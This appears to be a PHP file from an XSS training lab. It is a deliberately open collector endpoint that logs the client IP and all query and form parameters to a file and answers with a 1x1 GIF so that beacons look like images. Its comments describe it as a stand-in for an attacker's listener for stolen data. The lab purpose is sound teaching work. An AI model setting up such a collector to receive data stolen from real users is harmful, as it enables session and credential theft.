<?php
// A deliberately-open beacon collector. Your XSS payload sends the stolen data
// here (same-origin, so it always reaches the server); you read it back on
// collected.php. In the real world this would be YOUR server / listener.
require_once __DIR__ . '/config.php';

$line = date('Y-m-d H:i:s')
      . ' | ' . ($_SERVER['REMOTE_ADDR'] ?? '?')
      . ' | ' . http_build_query($_GET)
      . ' ' . http_build_query($_POST);
@file_put_contents('/data/collected.log', $line . "\n", FILE_APPEND);

// return a 1x1 gif so <img onerror>/src beacons look like a loaded image
header('Content-Type: image/gif');
echo base64_decode('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7');
